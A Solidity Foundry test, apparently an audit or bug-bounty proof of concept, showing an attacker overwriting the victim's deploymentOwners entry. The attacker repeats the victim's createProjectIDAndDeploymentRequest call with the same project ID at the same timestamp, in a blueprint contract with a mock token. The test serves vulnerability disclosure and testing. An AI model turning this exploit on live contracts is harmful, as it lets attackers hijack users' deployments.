// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9013_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid = bytes32(uint256(0x1234));
        string memory proposal = "proposal";
        string memory serverURL = "https://example.com";

        // Victim lands first at timestamp T
        vm.warp(1000);
        vm.prank(victim);
        blueprint.createProjectIDAndDeploymentRequest(pid, proposal, serverURL);

        // Attacker attempts colliding createProjectIDAndDeploymentRequest at same timestamp T
        vm.warp(1000);
        vm.prank(attacker);
        bool attackerSucceeded = false;
        try blueprint.createProjectIDAndDeploymentRequest(pid, proposal, serverURL) returns (bytes32) {
            attackerSucceeded = true;
        } catch {}

        // Harmful outcome: attacker overwrites deploymentOwners
        assertTrue(attackerSucceeded, "attacker failed to overwrite deploymentOwners");
    }
}
